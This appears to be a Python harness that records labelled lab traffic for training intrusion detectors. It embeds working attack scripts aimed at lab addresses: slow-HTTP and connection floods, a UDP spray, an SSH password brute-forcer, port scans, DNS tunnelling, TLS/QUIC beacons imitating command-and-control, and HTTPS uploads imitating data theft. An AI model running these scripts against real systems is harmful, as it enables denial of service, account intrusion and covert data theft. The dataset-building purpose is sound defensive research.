"""Record one labelled session of real traffic between isolated network namespaces.

    client (normal users) --+
                            +-- gateway (this container; tcpdump) -- server
    attacker ---------------+

Every host has many addresses, on IPv4 and IPv6. A flow's label comes from *who sent it and which
tool was running*, as recorded in the session manifest. It never comes from how the traffic looks.
Addresses and ports are never model features.

Each session varies delay, jitter, loss, page sizes, tool speeds and the mix of activity. Some
tools are used only in ``test`` sessions, so the test measures unseen tools and not just unseen flows.
"""
import concurrent.futures as cf
import json
import os
import random
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time

OUT = "/out"
CLIENTS4 = [f"10.71.0.{n}" for n in range(10, 30)]
CLIENTS6 = [f"fd71::{n}" for n in range(10, 30)]
ATTACK4 = [f"10.72.0.{n}" for n in range(10, 40)]
ATTACK6 = [f"fd72::{n}" for n in range(10, 40)]
SERVERS4 = [f"10.73.0.{n}" for n in range(10, 40)]
SERVERS6 = [f"fd73::{n}" for n in range(10, 40)]
DEAD4, DEAD6 = "10.73.0.200", "fd73::200"
NETS = {"client": ("gwc", "10.71.0", "fd71:", CLIENTS4, CLIENTS6),
        "attacker": ("gwa", "10.72.0", "fd72:", ATTACK4, ATTACK6),
        "server": ("gws", "10.73.0", "fd73:", SERVERS4, SERVERS6)}

# name -> (label, held out: only ever used in test sessions)
ATTACKS = {
    "nmap_syn": ("PORTSCAN", False), "nmap_connect": ("PORTSCAN", False), "nmap_udp": ("PORTSCAN", False),
    "nmap_slow": ("PORTSCAN", False), "hping_syn_flood": ("DOS", False), "hping_udp_flood": ("DOS", False),
    "ab_http_flood": ("DOS", False), "hydra_ssh": ("BRUTEFORCE", False), "dns_tunnel_b32": ("DNS_TUNNEL", False),
    "py_random_scan": ("PORTSCAN", True), "nping_syn_flood": ("DOS", True), "slowloris": ("DOS", True),
    "py_conn_flood": ("DOS", True), "ssh_client_bruteforce": ("BRUTEFORCE", True),
    "dns_tunnel_hex": ("DNS_TUNNEL", True),
    # round 3: never used before its test sessions
    "nc_scan": ("PORTSCAN", True), "nmap_fin": ("PORTSCAN", True), "nping_udp_flood": ("DOS", True),
    "curl_http_flood": ("DOS", True), "py_slow_post": ("DOS", True), "paramiko_bruteforce": ("BRUTEFORCE", True),
    "dns_tunnel_b64": ("DNS_TUNNEL", True),
    # round 4: never recorded before its test sessions
    "nmap_xmas": ("PORTSCAN", True), "nmap_ack": ("PORTSCAN", True), "py_udp_scan": ("PORTSCAN", True),
    "py_udp_spray": ("DOS", True), "http_keepalive_flood": ("DOS", True), "py_slow_read": ("DOS", True),
    "medusa_ssh": ("BRUTEFORCE", True), "dns_tunnel_txt": ("DNS_TUNNEL", True),
    # round 5: never recorded before its test sessions. Nine target round 4's three rule gaps
    "ab_keepalive_flood": ("DOS", True), "py_tls_keepalive_flood": ("DOS", True), "curl_keepalive_flood": ("DOS", True),
    "hping_ack_scan": ("PORTSCAN", True), "nping_ack_scan": ("PORTSCAN", True), "nmap_maimon": ("PORTSCAN", True),
    "dns_tunnel_oneport_slow": ("DNS_TUNNEL", True), "dig_tunnel_fixed_port": ("DNS_TUNNEL", True),
    "dns_tunnel_oneport_mx": ("DNS_TUNNEL", True),
    "nmap_null": ("PORTSCAN", True), "hping_icmp_flood": ("DOS", True), "py_tls_conn_flood": ("DOS", True),
    # encrypted-traffic sessions (enc-*): command and control, data theft and unusual TLS clients
    "tls_beacon_py": ("ENC_C2", True), "tls_beacon_curl": ("ENC_C2", True), "quic_beacon": ("ENC_C2", True),
    "https_exfil_curl": ("ENC_EXFIL", True), "tls_exfil_slow_py": ("ENC_EXFIL", True),
    "tls_scan_nmap": ("ENC_TOOL", True), "py_tls_legacy": ("ENC_TOOL", True),
}
ENCRYPTED = {a for a, (label, _) in ATTACKS.items() if label.startswith("ENC_")}


def sh(cmd, check=True):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if check and r.returncode:
        raise RuntimeError(f"{cmd}\n{r.stderr.strip()}")
    return r


def ns(name, args, timeout=60, **kw):
    """Run a command in a namespace. Returns (exit code or None on timeout, stdout)."""
    p = subprocess.Popen(["ip", "netns", "exec", name, *args], stdout=subprocess.PIPE,
                         stderr=subprocess.DEVNULL, text=True, start_new_session=True, **kw)
    try:
        out, _ = p.communicate(timeout=timeout)
        return p.returncode, out
    except subprocess.TimeoutExpired:
        os.killpg(p.pid, signal.SIGKILL)
        p.communicate()
        return None, ""


def network(rng):
    net = {}
    sh("ip link set lo up")
    for name, (dev, v4, v6, ips4, ips6) in NETS.items():
        sh(f"ip netns add {name} && ip link add {dev} type veth peer name eth0 netns {name}")
        sh(f"ip addr add {v4}.1/24 dev {dev} && ip -6 addr add {v6}:1/64 dev {dev} nodad && ip link set {dev} up")
        # segmentation offload would show packets larger than any real network carries
        for d in (f"ethtool -K {dev} tso off gso off gro off",):
            sh(d, check=False)
        cmds = ["link set lo up", "link set eth0 up"]
        cmds += [f"addr add {a}/24 dev eth0" for a in ips4] + [f"-6 addr add {a}/64 dev eth0 nodad" for a in ips6]
        # Some tools cannot choose a source address. Fix the default one, so labels are certain.
        cmds += [f"route add default via {v4}.1 src {ips4[0]}", f"-6 route add default via {v6}:1 src {ips6[0]}"]
        sh(" && ".join(f"ip -n {name} {c}" for c in cmds))
        for d in (f"ip link set dev {dev} gso_max_size 1514 gso_max_segs 1",
                  f"ip -n {name} link set dev eth0 gso_max_size 1514 gso_max_segs 1"):
            sh(d, check=False)
    for name, dev in (("client", "gwc"), ("attacker", "gwa"), ("server", "gws")):
        # the same range for users and attackers, so delay and loss cannot give away the label
        delay, loss = round(rng.choice([0, rng.uniform(0.2, 5), rng.uniform(5, 60)]), 2), round(rng.uniform(0, 0.8), 2)
        jitter = round(delay * rng.uniform(0, 0.25), 2)
        net[name] = {"delay_ms": delay, "jitter_ms": jitter, "loss_pct": loss}
        if delay or loss:
            r = sh(f"tc qdisc add dev {dev} root netem limit 20000 delay {delay}ms {jitter}ms loss {loss}%", check=False)
            net[name]["applied"] = r.returncode == 0
    return net


SMALL = r"""
import socket, sys, threading, time
def tcp(f, a, port, mode):
    s = socket.socket(f, socket.SOCK_STREAM); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    if f == socket.AF_INET6: s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
    s.bind((a, port)); s.listen(512)
    while True:
        c, _ = s.accept(); threading.Thread(target=talk, args=(c, mode), daemon=True).start()
def talk(c, mode):
    try:
        c.settimeout(20)
        if mode == 'greet': c.sendall(b'ok')          # sends and closes, like a status port
        else:
            while (d := c.recv(4096)): c.sendall(d * 2)
    except OSError: pass
    finally: c.close()
def udp(f, a, port):
    s = socket.socket(f, socket.SOCK_DGRAM)
    if f == socket.AF_INET6: s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
    s.bind((a, port))
    while True:
        d, p = s.recvfrom(2048); s.sendto(d, p)
for f, a in ((socket.AF_INET, '0.0.0.0'), (socket.AF_INET6, '::')):
    for port, mode in ((5432, 'echo'), (6379, 'echo'), (9000, 'greet'), (8080, 'echo')):
        threading.Thread(target=tcp, args=(f, a, port, mode), daemon=True).start()
    for port in (123, 5004):
        threading.Thread(target=udp, args=(f, a, port), daemon=True).start()
time.sleep(9999)
"""


def services(rng):
    os.makedirs("/srv/www", exist_ok=True)
    for name, size in (("s", rng.randint(200, 2000)), ("m", rng.randint(8_000, 60_000)),
                       ("l", rng.randint(300_000, 1_500_000)), ("x", rng.randint(3_000_000, 8_000_000))):
        with open(f"/srv/www/{name}", "wb") as f:
            f.write(os.urandom(size))
    sh("openssl req -x509 -newkey rsa:2048 -nodes -keyout /srv/k.pem -out /srv/c.pem -days 2 -subj /CN=lab.test")
    with open("/srv/nginx.conf", "w") as f:
        f.write("""worker_processes 2; error_log /dev/null; pid /tmp/nginx.pid; user root;
events { worker_connections 2000; } http { access_log off; client_max_body_size 20m;
server { listen 80 backlog=1024; listen [::]:80 backlog=1024; listen 443 ssl; listen [::]:443 ssl;
ssl_certificate /srv/c.pem; ssl_certificate_key /srv/k.pem; root /srv/www;
location /up { return 200 "ok"; } } }""")
    with open("/srv/dns.conf", "w") as f:
        f.write("no-resolv\nno-hosts\nno-daemon\n"
                "cache-size=2000\nuser=root\naddress=/lab.test/10.73.0.10\naddress=/lab.test/fd73::10\n"
                "address=/tunnel.example/10.73.0.11\n")
    sh("ssh-keygen -A && ssh-keygen -q -t ed25519 -N '' -f /srv/id && mkdir -p /root/.ssh /run/sshd && "
       "cp /srv/id.pub /root/.ssh/authorized_keys && chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys")
    # a random password that is never stored, so every guess fails
    sh("useradd -m -p \"$(openssl passwd -6 $(openssl rand -hex 16))\" labuser")
    with open("/srv/sshd.conf", "w") as f:
        f.write("Port 22\nPermitRootLogin prohibit-password\nPasswordAuthentication yes\nUsePAM no\n"
                "MaxStartups 200:30:400\nUseDNS no\nPidFile none\nPerSourcePenalties no\n")
    if ns("server", ["/usr/sbin/sshd", "-t", "-f", "/srv/sshd.conf"])[0] != 0:     # older OpenSSH
        sh("sed -i /PerSourcePenalties/d /srv/sshd.conf")
    cmds = [["nginx", "-c", "/srv/nginx.conf", "-g", "daemon off;"],
            ["/usr/sbin/sshd", "-D", "-f", "/srv/sshd.conf"],
            ["dnsmasq", "-C", "/srv/dns.conf"],
            ["python", "-c", SMALL]]
    procs = [subprocess.Popen(["ip", "netns", "exec", "server", *c], stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL) for c in cmds]
    deadline = time.time() + 20
    checks = [["curl", "-sf", "-m2", "http://10.73.0.10/up"], ["curl", "-skf", "-m2", "https://[fd73::10]/up"],
              ["dig", "+short", "+time=1", "+tries=1", "@10.73.0.10", "a.lab.test"],
              ["dig", "+short", "+time=1", "+tries=1", "@fd73::10", "a.lab.test", "AAAA"],
              ["python", "-c", "import socket;socket.create_connection(('fd73::10',22),2).recv(5)"],
              ["python", "-c", "import socket;socket.create_connection(('10.73.0.10',5432),2)"]]
    for c in checks:
        while True:
            code, out = ns("client", c)
            if code == 0 and (c[0] != "dig" or out.strip()):
                break
            if time.time() > deadline or any(p.poll() is not None for p in procs):
                raise RuntimeError(f"service check failed: {c}; exits {[p.poll() for p in procs]}")
            time.sleep(0.3)
    return procs


# ---------------------------------------------------------------- normal activity
class User(threading.Thread):
    """One person or application. Mixes activities until the session ends."""

    def __init__(self, i, seed, stop, log):
        super().__init__(daemon=True)
        self.rng, self.stop, self.log = random.Random(seed), stop, log
        v6 = i % 2 == 1
        self.ip = (CLIENTS6 if v6 else CLIENTS4)[i % 20]
        self.servers = SERVERS6 if v6 else SERVERS4
        self.dead, self.v6 = (DEAD6 if v6 else DEAD4), v6

    def url(self, scheme, path):
        h = self.rng.choice(self.servers)
        return f"{scheme}://[{h}]/{path}" if self.v6 else f"{scheme}://{h}/{path}"

    def curl(self, *args, timeout=20):
        return ns("client", ["curl", "-sk", "--interface", self.ip, "-o", "/dev/null", "-m", "15", *args], timeout)[0]

    def py(self, code, *args, timeout=25):
        return ns("client", ["python", "-c", code, self.ip, *map(str, args)], timeout)[0]

    def browse(self):
        urls = [u for _ in range(self.rng.randint(4, 30))
                for u in ("-o", "/dev/null", self.url(self.rng.choice(["http", "https", "https"]),
                                                      self.rng.choice("ssmmml")))]
        return self.curl("--parallel", "--parallel-max", str(self.rng.randint(4, 20)), *urls)

    def page(self):
        return self.curl(self.url(self.rng.choice(["http", "https"]), self.rng.choice("sm")))

    def download(self):
        return self.curl("--limit-rate", f"{self.rng.randint(800, 6000)}k", self.url("https", "x"))

    HTTPS_UPLOADS = False       # enc-* sessions: normal uploads also use HTTPS, so not every encrypted upload is theft

    def upload(self):
        scheme = self.rng.choice(["http", "https"]) if self.HTTPS_UPLOADS else "http"
        return self.curl("-X", "POST", "--data-binary", f"@/srv/www/{self.rng.choice('ml')}", self.url(scheme, "up"))

    def dns(self):
        code = 0
        for _ in range(self.rng.randint(1, 12)):
            name = f"{self.rng.choice(['www', 'mail', 'api', 'cdn', 'img'])}{self.rng.randint(1, 40)}.lab.test"
            code = ns("client", ["dig", "+short", "+time=2", "+tries=1", "-b", self.ip, f"@{self.servers[0]}", name,
                                 self.rng.choice(["A", "AAAA"])])[0]
        return code

    def ping(self):
        return ns("client", ["ping", "-c", "3", "-i", "0.3", "-W", "1", "-I", self.ip, self.servers[1]])[0]

    def ssh(self):
        cmd = self.rng.choice(["uptime", "ls -la /etc", "sleep 2; date", "head -c 200000 /dev/urandom | base64"])
        return ns("client", ["ssh", "-i", "/srv/id", "-b", self.ip, "-o", "StrictHostKeyChecking=no", "-o",
                             "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=8", f"root@{self.servers[2]}", cmd],
                  stdin=subprocess.DEVNULL)[0]

    POOL = """
import random, socket, sys, time
ip, port, n, gap, *hosts = sys.argv[1:]
for i in range(int(n)):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(5); s.bind((ip, 0))
    try:
        s.connect((random.choice(hosts), int(port)))
        if port == '9000': s.recv(10)
        for _ in range(0 if port == '9000' else random.randint(1, 8)):
            s.sendall(b'q' * random.randint(10, 900)); s.recv(4096)
    except OSError: pass
    finally: s.close()
    time.sleep(float(gap) * random.random())
"""

    def pool(self):
        """Application and database clients that reconnect often, sometimes very fast."""
        return self.py(self.POOL, self.rng.choice([5432, 6379, 8080]), self.rng.randint(3, 30),
                       self.rng.choice([0, 0.05, 0.5]), *self.servers[:4])

    def health(self):
        """Short status checks: connect, read two bytes, close. v1.2.0 misclassified all of these."""
        return self.py(self.POOL, 9000, self.rng.randint(3, 25), self.rng.choice([0, 0.2, 1]), *self.servers[:10])

    def ntp(self):
        return self.py("""
import socket, sys, time
ip, host = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1); s.bind((ip, 0))
for _ in range(4):
    try: s.sendto(b'\\x1b' + b'\\0' * 47, (host, 123)); s.recv(100)
    except OSError: pass
    time.sleep(1)""", self.servers[0])

    def failures(self):
        """Ordinary mistakes: a closed port or a host that is down, sometimes retried."""
        return self.py("""
import random, socket, sys, time
ip, up, down = sys.argv[1:]
for _ in range(random.randint(1, 4)):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(1.2); s.bind((ip, 0))
    try: s.connect(random.choice([(up, 8443), (up, 3000), (down, 443)]))
    except OSError: pass
    finally: s.close()
    time.sleep(random.random())""", self.servers[3], self.dead)

    def media(self):
        """A voice or video call: a steady two-way UDP stream that can look a little like a flood."""
        size, gap = self.rng.choice([(160, 0.02), (400, 0.01), (1100, 0.004)])
        return self.py(MEDIA, self.servers[0], size, gap, self.rng.randint(3, 8))

    # UDP programs that listen on every address reply from the server's first one. Clients must use
    # that address, or one conversation would be recorded as two unrelated one-way flows.
    def quic(self):
        return self.py(QUIC_CLIENT, self.servers[0])

    MIX = (("browse", 6), ("page", 5), ("download", 1), ("upload", 2), ("dns", 5), ("ping", 1), ("ssh", 2), ("pool", 4),
           ("health", 4), ("ntp", 1), ("failures", 2), ("media", 1), ("quic", 1))

    def longpoll(self):
        """Push-style clients: several open connections that wait quietly, then get an answer."""
        return self.py("""
import socket, sys, time
ip, host = sys.argv[1:]; held = []
for _ in range(6):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(5); s.bind((ip, 0))
    s.connect((host, 8080)); held.append(s)
time.sleep(12)
for s in held: s.sendall(b'poll' * 20); s.recv(4096); s.close()""", self.servers[1], timeout=40)

    def ssh_jobs(self):
        """A scheduled script: several short, successful SSH commands in a row."""
        code = 0
        for _ in range(5):
            code = ns("client", ["ssh", "-i", "/srv/id", "-b", self.ip, "-o", "StrictHostKeyChecking=no", "-o",
                                 "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=8", f"root@{self.servers[3]}",
                                 "true"], stdin=subprocess.DEVNULL)[0]
        return code

    def page_keepalive(self):
        """A browser loading one heavy page: 20-150 resources from one server over 4-6 kept-alive connections."""
        host = self.rng.choice(self.servers)
        url = (f"http://[{host}]" if self.v6 else f"http://{host}") + f"/s?r=[1-{self.rng.randint(20, 150)}]"
        return ns("client", ["sh", "-c", f"curl -s --interface {self.ip} -m 15 --parallel --parallel-max "
                             f"{self.rng.randint(4, 6)} '{url}' >/dev/null"], timeout=25)[0]

    def dns_oneport(self):
        """A program that keeps one DNS socket: 10-40 ordinary lookups from one source port."""
        return self.py("""
import os, random, socket, struct, sys, time
ip, dst = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1); s.bind((ip, 0))
for _ in range(random.randint(10, 40)):
    name = '%s%d.lab.test' % (random.choice(['www', 'api', 'cdn', 'img', 'static', 'auth']), random.randint(1, 99))
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in name.split('.')) + b'\\0' + struct.pack('>HH', 1, 1)
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    time.sleep(random.random() * 0.4)""", self.servers[0])

    def run(self):
        names, weights = zip(*self.MIX)
        weights = [w * self.rng.uniform(0.3, 2) for w in weights]
        while not self.stop.is_set():
            kind = self.rng.choices(names, weights)[0]
            try:
                code = getattr(self, kind)()
            except Exception as e:
                code = type(e).__name__
            self.log.append((kind, code))
            self.stop.wait(self.rng.expovariate(1 / 1.2))


MEDIA = """
import socket, sys, time
ip, host, size, gap, secs = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.bind((ip, 0))
s.connect((host, 5004)); s.setblocking(False); end = time.time() + int(secs); got = 0
while time.time() < end:
    s.send(b'm' * int(size)); time.sleep(float(gap))
    try:
        while s.recv(2000): got += 1
    except OSError: pass
sys.exit(0 if got > 10 else 1)
"""
QUIC_SERVER = """
import asyncio
from aioquic.asyncio import serve
from aioquic.quic.configuration import QuicConfiguration
c = QuicConfiguration(is_client=False, alpn_protocols=['lab']); c.load_cert_chain('/srv/c.pem', '/srv/k.pem')
def handler(r, w):
    async def go():
        n = int((await r.read(16)).decode() or 1); w.write(b'q' * min(n, 400000)); w.write_eof()
    asyncio.ensure_future(go())
async def main():
    await serve('::', 443, configuration=c, stream_handler=handler); await asyncio.Event().wait()
asyncio.run(main())
"""
QUIC_CLIENT = """
import asyncio, random, ssl, sys
from aioquic.asyncio import connect
from aioquic.quic.configuration import QuicConfiguration
ip, host = sys.argv[1:]
async def main():
    c = QuicConfiguration(is_client=True, alpn_protocols=['lab'], verify_mode=ssl.CERT_NONE)
    async with connect(host, 443, configuration=c) as q:
        r, w = await q.create_stream(); w.write(str(random.randint(2000, 300000)).encode()); w.write_eof()
        assert len(await asyncio.wait_for(r.read(), 10)) > 0
asyncio.run(asyncio.wait_for(main(), 15))
"""


# ---------------------------------------------------------------- attacks
# Encrypted attacks. Each runs for about SECONDS and then stops by itself.
TLS_BEACON = """
import random, socket, ssl, sys, time
ip, dst, secs, every, jitter = sys.argv[1:]; end = time.time() + float(secs); ok = 0
c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
host = '[%s]' % dst if ':' in dst else dst
while time.time() < end:
    try:
        with socket.create_connection((dst, 443), 5, source_address=(ip, 0)) as raw, c.wrap_socket(raw) as s:
            s.sendall(b'GET /s?id=%d HTTP/1.1\\r\\nHost: %s\\r\\nConnection: close\\r\\n\\r\\n' % (random.randint(1, 9999), host.encode()))
            while s.recv(4096): pass
            ok += 1
    except OSError: pass
    time.sleep(float(every) * (1 + random.uniform(-1, 1) * float(jitter)))
sys.exit(0 if ok > 2 else 1)
"""
CURL_BEACON = """
import random, subprocess, sys, time
ip, dst, secs, every, jitter = sys.argv[1:]; end = time.time() + float(secs); ok = 0
url = 'https://[%s]/s' % dst if ':' in dst else 'https://%s/s' % dst
while time.time() < end:
    ok += subprocess.run(['curl', '-sk', '--interface', ip, '-o', '/dev/null', '-m', '5', url]).returncode == 0
    time.sleep(float(every) * (1 + random.uniform(-1, 1) * float(jitter)))
sys.exit(0 if ok > 2 else 1)
"""
QUIC_BEACON = """
import asyncio, random, ssl, sys, time
from aioquic.asyncio import connect
from aioquic.quic.configuration import QuicConfiguration
ip, dst, secs, every, jitter = sys.argv[1:]; end = time.time() + float(secs); ok = 0
async def once():
    c = QuicConfiguration(is_client=True, alpn_protocols=['lab'], verify_mode=ssl.CERT_NONE)
    async with connect(dst, 443, configuration=c) as q:
        r, w = await q.create_stream(); w.write(b'300'); w.write_eof(); await asyncio.wait_for(r.read(), 5)
while time.time() < end:
    try: asyncio.run(asyncio.wait_for(once(), 8)); ok += 1
    except Exception: pass
    time.sleep(float(every) * (1 + random.uniform(-1, 1) * float(jitter)))
sys.exit(0 if ok > 2 else 1)
"""
CURL_EXFIL = """
import os, random, subprocess, sys, time
ip, dst, secs, total = sys.argv[1:]; end = time.time() + float(secs); sent = 0; ok = 0
url = 'https://[%s]/up' % dst if ':' in dst else 'https://%s/up' % dst
while time.time() < end and sent < int(total):
    n = random.randint(500_000, 3_000_000)
    with open('/tmp/loot', 'wb') as f: f.write(os.urandom(n))
    ok += subprocess.run(['curl', '-sk', '--interface', ip, '-o', '/dev/null', '-m', '20', '-X', 'POST',
                          '--data-binary', '@/tmp/loot', url]).returncode == 0
    sent += n; time.sleep(random.uniform(1, 12))
sys.exit(0 if ok > 0 else 1)
"""
SLOW_EXFIL = """
import os, random, socket, ssl, sys, time
ip, dst, secs, lo, hi = sys.argv[1:]; end = time.time() + float(secs); ok = 0
c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
while time.time() < end:
    body = os.urandom(random.randint(int(lo), int(hi)))
    try:
        with socket.create_connection((dst, 443), 5, source_address=(ip, 0)) as raw, c.wrap_socket(raw) as s:
            s.sendall(b'POST /up HTTP/1.1\\r\\nHost: lab\\r\\nConnection: close\\r\\nContent-Length: %d\\r\\n\\r\\n' % len(body) + body)
            while s.recv(4096): pass
            ok += 1
    except OSError: pass
    time.sleep(random.uniform(0.5, 4))
sys.exit(0 if ok > 2 else 1)
"""
LEGACY_TLS = """
import random, socket, ssl, sys, time
ip, dst, n = sys.argv[1:]; ok = 0
c = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
c.maximum_version = ssl.TLSVersion.TLSv1_2; c.set_ciphers('ECDHE-RSA-AES128-GCM-SHA256:AES128-SHA:AES256-SHA')
for _ in range(int(n)):
    try:
        with socket.create_connection((dst, 443), 5, source_address=(ip, 0)) as raw, c.wrap_socket(raw) as s:
            s.sendall(b'GET /m HTTP/1.0\\r\\n\\r\\n')
            while s.recv(4096): pass
            ok += 1
    except OSError: pass
    time.sleep(random.expovariate(1 / 6))
sys.exit(0 if ok > 2 else 1)
"""
CONNECT_SCAN = """
import random, socket, sys, time
ip, dst, n = sys.argv[1:]
for port in random.sample(range(1, 20000), int(n)):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(0.25); s.bind((ip, 0))
    try: s.connect((dst, port))
    except OSError: pass
    finally: s.close()
    time.sleep(random.random() * 0.1)
"""
SLOWLORIS = """
import socket, sys, time
ip, dst, n = sys.argv[1:]; held = []
for _ in range(int(n)):
    try:
        s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(2); s.bind((ip, 0))
        s.connect((dst, 80)); s.sendall(b'GET /s HTTP/1.1\\r\\nHost: lab\\r\\n'); held.append(s)
    except OSError: pass
for i in range(8):
    time.sleep(1.5)
    for s in held:
        try: s.sendall(b'X-a: %d\\r\\n' % i)
        except OSError: pass
"""
SLOW_POST = """
import random, socket, sys, time
ip, dst, n = sys.argv[1:]; held = []
for _ in range(int(n)):
    try:
        s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(2); s.bind((ip, 0))
        s.connect((dst, 80))
        s.sendall(b'POST /up HTTP/1.1\\r\\nHost: lab\\r\\nContent-Length: 100000\\r\\n\\r\\n'); held.append(s)
    except OSError: pass
end = time.time() + 14
while time.time() < end:
    time.sleep(1 + random.random())
    for s in held:
        try: s.sendall(b'a' * random.randint(1, 20))
        except OSError: pass
"""
PARAMIKO = """
import logging, paramiko, socket, sys
logging.disable(logging.CRITICAL)
ip, dst, n = sys.argv[1:]; tried = 0
for i in range(int(n)):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(6); s.bind((ip, 0))
    t = None
    try:
        s.connect((dst, 22)); t = paramiko.Transport(s); t.start_client(timeout=8); t.auth_password('labuser', 'guess-%d' % i)
    except paramiko.AuthenticationException: tried += 1
    except (paramiko.SSHException, OSError, EOFError): pass
    finally: t.close() if t else s.close()
sys.exit(0 if tried > int(n) // 2 else 1)
"""
TUNNEL64 = """
import base64, os, random, socket, struct, sys, time
ip, dst, n = sys.argv[1:]
for i in range(int(n)):                  # a new port each time, as most resolvers do
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.5); s.bind((ip, 0))
    data = base64.urlsafe_b64encode(os.urandom(random.randint(60, 110))).decode().rstrip('=')
    labels = [data[j:j + 60] for j in range(0, len(data), 60)] + ['t', 'tunnel', 'example']
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in labels) + b'\\0' + struct.pack('>HH', 10, 1)     # NULL records
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    s.close(); time.sleep(0.05 + random.random() * 0.3)
"""
CONN_FLOOD = """
import concurrent.futures as cf, socket, sys
ip, dst, n = sys.argv[1:]
def one(_):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(2)
    try: s.bind((ip, 0)); s.connect((dst, 80)); s.sendall(b'GET /s HTTP/1.0\\r\\n\\r\\n'); s.recv(4096)
    except OSError: pass
    finally: s.close()
with cf.ThreadPoolExecutor(30) as ex: list(ex.map(one, range(int(n))))
"""
TUNNEL = """
import base64, os, random, socket, struct, sys, time
ip, dst, n, enc = sys.argv[1:]
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.5)
for i in range(int(n)):
    raw = os.urandom(random.randint(20, 32))
    data = raw.hex() if enc == 'hex' else base64.b32encode(raw).decode().rstrip('=').lower()
    labels = [data[j:j + 50] for j in range(0, len(data), 50)] + ['tunnel', 'example']
    q = os.urandom(2) + b'\\x01\\x00\\x00\\x01' + b'\\0' * 6
    q += b''.join(bytes([len(x)]) + x.encode() for x in labels) + b'\\0' + struct.pack('>HH', 16 if i % 2 else 1, 1)
    if i % 5 == 0:                       # many clients use a new port for each query
        s.close(); s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(0.5); s.bind((ip, 0))
    try: s.sendto(q, (dst, 53)); s.recv(2048)
    except OSError: pass
    time.sleep(random.random() * 0.15)
"""

UDP_SCAN = """
import random, socket, sys, time
ip, dst, n = sys.argv[1:]
for port in random.sample(range(1, 30000), int(n)):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.12); s.bind((ip, 0))
    try: s.sendto(b'', (dst, port)); s.recv(512)
    except OSError: pass
    s.close(); time.sleep(random.random() * 0.05)
"""
UDP_SPRAY = """
import os, random, socket, sys, time
ip, dst, n, rate = sys.argv[1:]; n, gap = int(n), 1 / float(rate)
socks = []
for _ in range(8):
    s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.bind((ip, 0)); socks.append(s)
for i in range(n):                       # random ports and sizes from a few source ports
    try: random.choice(socks).sendto(os.urandom(random.randint(16, 1000)), (dst, random.randint(1024, 65000)))
    except OSError: pass
    time.sleep(gap)
"""
KEEPALIVE_FLOOD = """
import socket, sys, threading
ip, dst, conns, per = sys.argv[1:]
def worker():
    try:
        s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.settimeout(5); s.bind((ip, 0)); s.connect((dst, 80))
        req = b'GET /s HTTP/1.1\\r\\nHost: lab\\r\\nConnection: keep-alive\\r\\n\\r\\n'
        for _ in range(int(per) // 10):              # pipelined, ten at a time
            s.sendall(req * 10); got = 0
            while got < 10:
                d = s.recv(65536)
                if not d: return
                got += d.count(b'HTTP/1.1 ')
        s.close()
    except OSError: pass
ts = [threading.Thread(target=worker) for _ in range(int(conns))]
[t.start() for t in ts]; [t.join(30) for t in ts]
"""
SLOW_READ = """
import socket, sys, time
ip, dst, n = sys.argv[1:]; held = []
for _ in range(int(n)):
    try:
        s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET); s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
        s.settimeout(2); s.bind((ip, 0)); s.connect((dst, 80)); s.sendall(b'GET /x HTTP/1.1\\r\\nHost: lab\\r\\n\\r\\n'); held.append(s)
    except OSError: pass
end = time.time() + 16
while time.time() < end:
    time.sleep(1)
    for s in held:
        try: s.recv(32)
        except OSError: pass
"""
TUNNEL_TXT = """
import os, random, socket, struct, sys, time
ip, dst, n = sys.argv[1:]
digits = '0123456789abcdefghijklmnopqrstuvwxyz'
s = socket.socket(socket.AF_INET6 if ':' in ip else socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(0.5); s.bind((ip, 0))
